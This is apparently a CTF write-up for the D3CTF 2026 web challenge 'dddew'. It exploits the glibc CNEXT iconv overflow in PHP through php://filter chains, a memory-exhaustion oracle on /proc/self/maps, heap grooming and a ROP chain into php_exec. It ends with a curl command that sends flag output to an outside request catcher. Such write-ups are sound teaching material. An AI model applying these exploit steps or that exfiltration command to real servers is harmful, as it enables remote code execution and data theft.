<!-- 来源：https://ghproxy.net/https://raw.githubusercontent.com/hax1ng/d3ctf-2026-writeups/main/web/dddew/README.md ｜ 抓取：2026-10-13 17:51 ｜ 发布：unknown -->
# D³CTF 2026 — dddɘw Writeup

> 赛事：D3CTF2026 ｜ 方向：web ｜ 原文：https://ghproxy.net/https://raw.githubusercontent.com/hax1ng/d3ctf-2026-writeups/main/web/dddew/README.md
> 发布日期：**未能从页面识别（unknown）** ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

# D³CTF 2026 — dddɘw Writeup

## TL;DR

This looked like a normal video-streaming web challenge, but the interesting
line was:

```php
$v[$y] = md5_file($z);
```

The attacker controls `$z`, so PHP will open almost any stream wrapper we give
it, including a chain of `php://filter` filters.

The container used a vulnerable version of glibc's
`ISO-2022-CN-EXT` converter. That is the bug commonly called **CNEXT**. A
specially chosen Unicode character makes `iconv()` write one byte past the end
of a PHP stream bucket. The challenge added several custom PHP allocator
hardening patches, so the usual public CNEXT exploit did not work unchanged.

The final route was:

1. Use a PHP-filter memory-exhaustion oracle to read `/proc/self/maps`.
2. Leak the PHP PIE base and the correct 2 MiB Zend heap chunk.
3. Groom PHP's heap with an HLS playlist and compressed stream buckets.
4. Use the CNEXT one-byte overflow to redirect a temporary stream pointer.
5. Make PHP close a fake stream whose `close` function points to a stack-pivot
   gadget.
6. ROP into PHP's own `php_exec()` function.
7. Run `/readflag` and send its output to a temporary request catcher.

The flag was:

```text
d3ctf{N0w-lT_1S_TIME_TO_H0ld-@_FuN3RaL_For_ctf.1217}
```

---

## What the application does

The service pretends to be a tiny media server. `GET /Items` returns a video
ID, and the interesting endpoint is:

```text
POST /Videos/<id>/stream
```

It accepts an HLS-style playlist. The important part of `index.php` is:

```php
function c($x, $y, $z) {
    if (
        !is_string($x) ||
        !is_string($y) ||
        !is_string($z) ||
        strlen($x) > 1048576 ||
        strlen($y) > 256 ||
        strlen($z) > 262144
    ) {
        http_response_code(400);
        exit;
    }

    $v = json_decode($x, true);
    if (!is_array($v)) {
        $v = [];
    }

    header('Content-Type: application/json');
    $v[$y] = md5_file($z);
    echo json_encode($v);
    exit;
}
```

The HLS parser lets us choose all three values. In particular, `$z` can be:

```text
php://filter/<filters>/resource=<resource>
```

`md5_file()` does not just accept ordinary filenames. It asks PHP's stream
layer to open the supplied path, so all the PHP filters are available to us.

A minimal request looked like this:

```text
#EXTM3U
#EXT-X-SESSION-DATA:DATA-ID=catalog,VALUE=%7B%7D
#EXT-X-SESSION-DATA:DATA-ID=slot,VALUE=result
php://filter/convert.base64-encode/resource=/proc/self/maps
```

We only receive the MD5, not the file contents, but that is still enough to
build an error oracle later.

---

## The intended vulnerability: CNEXT

The Docker image restores Ubuntu 22.04's vulnerable
`ISO-2022-CN-EXT.so`. That was a large hint.

### The bug in plain English

Think of a PHP stream bucket as a box with exactly enough room for its data.
The vulnerable character converter occasionally needs to append a four-byte
escape sequence. It checks the remaining room incorrectly and may write that
sequence when only three bytes are left.

That gives us a **one-byte heap overflow**.

The UTF-8 character I used was:

```python
bug = "劄".encode()
```

When it reaches the vulnerable conversion path, glibc emits an ISO-2022 escape
sequence and writes one byte outside the current bucket.

One byte does not sound exciting, but heap objects are full of pointers. If we
arrange the boxes carefully, that extra byte lands on the low byte of a nearby
pointer. Changing only the low byte is enough to redirect it somewhere else
inside the same heap area.

---

## Why the stock CNEXT exploit was not enough

The challenge included three PHP patches.

### 1. Separate allocator zones

The Zend allocator was split into two zones:

```c
#define ZEND_MM_ZONE_DEFAULT   0
#define ZEND_MM_ZONE_USERINPUT 1
```

Memory containing raw user input goes into one zone, while normal PHP objects
use the other. This ruins many simple heap-layout assumptions.

### 2. Hardened allocator metadata

The freelists have shadow values, and some important heap handlers were moved
into a read-only page. In other words, the easy plan of corrupting a freelist
or overwriting allocator callbacks was intentionally blocked.

### 3. Safe unlink checks for stream buckets

The bucket unlink function now verifies both directions of the linked list:

```c
if (bucket->prev->next != bucket) {
    return;
}

if (bucket->next->prev != bucket) {
    return;
}
```

That closes another common route used by public CNEXT proofs of concept.

So instead of attacking a freelist or bucket link, I targeted a regular pointer
inside a temporary PHP stream object.

---

## Local setup

I built and ran the supplied container first. My local endpoint was:

```text
http://127.0.0.1:8086/Videos/8b1d262e/stream
```

Because this was local, I could read the PHP-FPM worker's maps directly:

```bash
docker exec dddew pgrep -o -f 'php-fpm: pool'
docker exec dddew cat /proc/<pid>/maps
```

The important mappings were:

* the PHP binary,
* libc, and
* the two 2 MiB Zend allocator chunks.

The normal stream objects were in the default allocator zone, not the
user-input zone.

This made local development much easier: first make the memory corruption and
ROP reliable, then solve the address-leak problem separately for remote.

---

## Building controlled stream buckets

The payload uses the standard PHP-filter "Russian doll" trick:

```python
def raw_deflate(data):
    obj = zlib.compressobj(9, zlib.DEFLATED, -15, 9)
    return obj.compress(data) + obj.flush()

def chunk(data, size=None):
    if size is None:
        size = len(data) + 8
    header = f"{len(data):x}".rjust(size - len(data) - 2, "0").encode()
    return header + b"\n" + data + b"\n"

def russian_doll(data):
    return chunk(data, 0x8000)
```

I created 80 controlled chunks, each containing `0x30` useful bytes:

```python
buckets = []

for index in range(80):
    if index == 0:
        data = bytearray(b"A" * 0x30)
        data[-len(bug):] = bug
    else:
        begin = (index - 1) * 0x30
        data = bytearray(
            encoded_blob[begin:begin + 0x30].ljust(0x30, b"A")
        )

    buckets.append(bytes(data))
```

The final resource was compressed twice:

```python
pages = b"".join(russian_doll(bucket) for bucket in buckets)
resource = raw_deflate(raw_deflate(pages)).ljust(0x400, b"\0")
resource = b"data:text/plain;base64," + base64.b64encode(resource)
```

PHP then processed it with:

```text
zlib.inflate
|zlib.inflate
|dechunk
|convert.iconv.UTF-8.ISO-2022-CN-EXT
|convert.base64-decode
```

There are two useful ideas here:

1. The nested compression and `dechunk` filters give predictable bucket sizes.
2. `ISO-2022-CN-EXT` is mostly seven-bit data, which would normally make it
   hard to place raw 64-bit pointers. Adding `convert.base64-decode` after the
   vulnerable filter turns attacker-controlled Base64 into arbitrary binary
   bytes, including full pointers.

I prepended three `A` characters before the encoded blob to get the Base64
alignment I needed:

```python
encoded_blob = b"AAA" + base64.b64encode(blob)
```

---

## Heap grooming with harmless HLS comments

The HLS parser ignores lines beginning with `#`, but PHP still has to allocate
and copy them. Five 199-byte comment lines gave a stable arrangement:

```python
lines = []

for index in range(5):
    line = bytearray(b"#" + bytes([0x41 + index]) * 198)
    lines.append(bytes(line) + b"\n")
```

After grooming, the useful addresses relative to the default heap chunk were:

| Object | Address |
|---|---:|
| Attacker blob byte 0 | `heap + 0x52c7` |
| Fake stream operations | `heap + 0x5318` |
| Fake `php_stream` | `heap + 0x5348` |
| Real inner temporary stream | `heap + 0x5380` |
| Outer temporary stream | `heap + 0x5460` |
| Stable command copy | `heap + 0x7097` |

The vulnerable iconv conversion corrupts the low byte of the outer temporary
stream's `innerstream` pointer. Instead of pointing to the real inner stream at
`heap + 0x5380`, it points to my fake object at `heap + 0x5348`.

That is the central trick of the exploit.

---

## Turning a fake stream into instruction control

A PHP stream contains a pointer to a `php_stream_ops` table. It is basically a
list of function pointers for operations such as read, write, flush, and
close.

The fake stream starts with a pointer to a fake operations table:

```python
fake_stream = heap + 0x5348
fake_ops = fake_stream - 0x30

blob[0x81:0x89] = p64(fake_ops)
```

I put a `leave; ret` gadget into the fake table's `close` slot:

```python
blob[0x61:0x69] = p64(php + PHP_LEAVE_RET)
```

When PHP cleans up the corrupted temporary stream, it believes my fake stream
is real and calls:

```text
fake_stream->ops->close(fake_stream, ...)
```

That actually calls `leave; ret`, pivoting the stack into the fake stream.

One field needed special care:

```text
fake_stream + 0x28 = writefilters.head
```

It must stay zero. Otherwise PHP tries to flush a fake filter chain before
reaching the close callback and crashes too early.

---

## Local ROP

Locally, libc was easy to read from `/proc/<pid>/maps`, so the first successful
chain was just:

```text
leave; ret
pop rdi; ret
pointer to command
system
```

For the supplied libc:

```python
leave_ret  = libc + 0x4DA83
pop_rdi    = libc + 0x2A3E5
system     = libc + 0x50D70
```

The local command wrote the result to `/tmp/f`:

```text
id>/tmp/f;/readflag>>/tmp/f 2>&1
```

A `502 Bad Gateway` was expected. The worker crashes after the useful work is
done, but the command has already run.

---

## Leaking remote addresses

The remote server had ASLR, so hardcoded local addresses were useless.
Fortunately, the same `md5_file()` primitive can be turned into a
PHP-filter oracle that reads `/proc/self/maps`.

### Memory-exhaustion oracle

The basic "blow up" filter is:

```python
BLOW_UP = "|".join(["convert.iconv.L1.UCS-4"] * 15)
```

Each Latin-1 to UTF-32 conversion makes the data roughly four times larger.
Repeated 15 times, a non-empty input runs into PHP's memory limit.

That creates a one-bit answer:

* HTTP `500`: the selected data survived and was expanded until OOM.
* HTTP `200`: the selected data was removed before the expansion.

The filter-chain oracle does roughly this:

1. Base64-encode `/proc/self/maps`.
2. Rotate and flip the stream until a chosen Base64 character is first.
3. Use `dechunk` as a character test.
4. Append the blow-up filters.
5. Interpret `500` or `200` as true or false.

Repeating those tests recovers one Base64 character at a time, which can then
be decoded back into `/proc/self/maps`.

The oracle class only needed to send its filter chain through the HLS body:

```python
class HLSOracle(Bruteforcer):
    def send(self, filters):
        path = (
            f"php://filter/{filters}/"
            f"resource=/proc/self/maps"
        )

        response = self.session.post(
            self.url,
            data=hls_body(path),
            headers={
                "Content-Type": "application/vnd.apple.mpegurl"
            },
            timeout=35,
        )

        return response.status_code == 500
```

### FPM worker annoyance

PHP-FPM had multiple workers. A request might hit worker A, then the next
oracle request might hit worker B. Their loaded `gconv` modules and heap maps
can differ, which makes the oracle appear to lie.

I normalized the workers by sending concurrent batches that:

* triggered the OOM path,
* loaded every converter used by the oracle, and
* loaded `ISO-2022-CN-EXT`.

During the final address recovery and exploit, I temporarily occupied the
other workers with slow but finite HTTP-wrapper reads. That left one worker
handling the oracle and exploit requests consistently. The important word is
**finite**: permanently blocking FPM workers is a great way to accidentally
kill your own challenge instance.

The useful remote addresses were:

```text
PHP PIE base:       0x574903400000
default heap chunk: 0x7a1eecc00000
```

---

## Remote ROP without a libc leak

Leaking libc as well would have worked, but it was unnecessary. The supplied
PHP binary was PIE, and I already had its base.

Useful offsets in `php-fpm` were:

```python
PHP_LEAVE_RET   = 0x258563
PHP_POP_RDI_RET = 0x2089FF
PHP_POP_RSI_RET = 0x207509
PHP_POP_RSP_RET = 0x205F71
PHP_EXEC        = 0x4BBD40
```

`php_exec()` has this signature:

```c
int php_exec(
    int type,
    const char *cmd,
    zval *array,
    zval *return_value
);
```

I used type `3`, the passthrough mode, and supplied the command pointer as the
second argument.

The first stage inside the fake stream was:

```python
blob[0x81:0x89] = p64(fake_ops)
blob[0x89:0x91] = p64(php + PHP_POP_RDI_RET)
blob[0x91:0x99] = p64(3)
blob[0x99:0xA1] = p64(php + PHP_POP_RSP_RET)
blob[0xA1:0xA9] = p64(rop_chain)
```

This does:

```text
leave; ret
pop rdi; ret       # rdi = 3
pop rsp; ret       # move to a safer second-stage stack
```

The second stage was placed in an aligned gap before the fake operations
table:

```python
rop_chain = heap + 0x52C7 + 0x39

blob[0x39:0x41] = p64(php + PHP_POP_RSI_RET)
blob[0x41:0x49] = p64(command_copy)
blob[0x49:0x51] = p64(php + PHP_EXEC)
```

The stack alignment matters. An earlier unaligned version reached
`php_exec()`, but crashed inside libc's process-spawning code before the child
could be created.

---

## Getting the flag back

My first idea was to write the flag into the web root. That worked in my
modified local container, but the original challenge image copied the site as
root. The PHP-FPM `work` user could not create a new file there.

The passthrough output was also buffered, so crashing the worker immediately
after `php_exec()` caused nginx to replace it with a `502` page.

The simplest reliable solution was an outbound HTTP request. The command had
to be short because it shared a small safe area with the ROP data:

```text
curl -g d3x7q9.requestcatcher.com/$(/readflag)
```

I opened the request catcher's WebSocket before sending the exploit. The
callback arrived as:

```json
{
  "method": "GET",
  "path": "/d3ctf{N0w-lT_1S_TIME_TO_H0ld-@_FuN3RaL_For_ctf.1217}"
}
```

Meanwhile the exploit request itself returned:

```text
HTTP 502 Bad Gateway
```

That was fine. In memory-corruption challenges, "the worker died" and "the
exploit failed" are not the same thing. The child command had already sent the
flag.

---

## Final payload shape

At a high level, the final HLS request was:

```text
#EXTM3U
#AAAA...                         <- heap grooming / command copy
#BBBB...
#CCCC...
#DDDD...
#EEEE...
#EXT-X-SESSION-DATA:DATA-ID=catalog,VALUE=<JSON>
#EXT-X-SESSION-DATA:DATA-ID=slot,VALUE=result
php://filter/read=zlib.inflate
|zlib.inflate
|dechunk
|convert.iconv.UTF-8.ISO-2022-CN-EXT
|convert.base64-decode
/resource=data:text/plain;base64,<compressed buckets>
```

Inside the decompressed buckets were:

* the `劄` trigger at the end of the first `0x30`-byte bucket,
* the fake `php_stream_ops`,
* the fake `php_stream`,
* the stack-pivot ROP chain, and
* the command string.

---

## Things that cost me time

### A `502` is not a useful success test by itself

Both a correct exploit and a completely wrong heap address can kill a worker.
I needed an external side effect to distinguish them.

### The web root was not writable remotely

Always check ownership in the original image, not just in a container that has
been modified during debugging.

### Multiple FPM workers make an oracle noisy

The address leak was much more stable after loading the same converters in all
workers and pinning the important requests to one remaining worker.

### Stack alignment still matters in ROP

The chain reached `php_exec()` with the correct arguments but initially died in
`popen()`. Aligning the second-stage ROP stack to 16 bytes fixed it.

### Fake objects must satisfy code reached before the hijacked callback

It was not enough to set the fake `close` pointer. PHP first looked at fields
such as `writefilters`. Leaving those fields nonzero made it crash before
calling the fake operation table.

---

## Takeaway

This challenge was a fun example of why a one-byte overflow can still be
powerful. The custom patches removed the obvious allocator attacks, but they
could not change the basic fact that a nearby stream pointer was partially
overwriteable.

The final exploit was less about smashing lots of memory and more about
carefully arranging a tiny redirect:

```text
one-byte overflow
    -> fake temporary stream
    -> fake operations table
    -> stack pivot
    -> php_exec()
    -> /readflag
```

Once the heap layout and address leaks were stable, that tiny chain was enough
for full remote code execution.

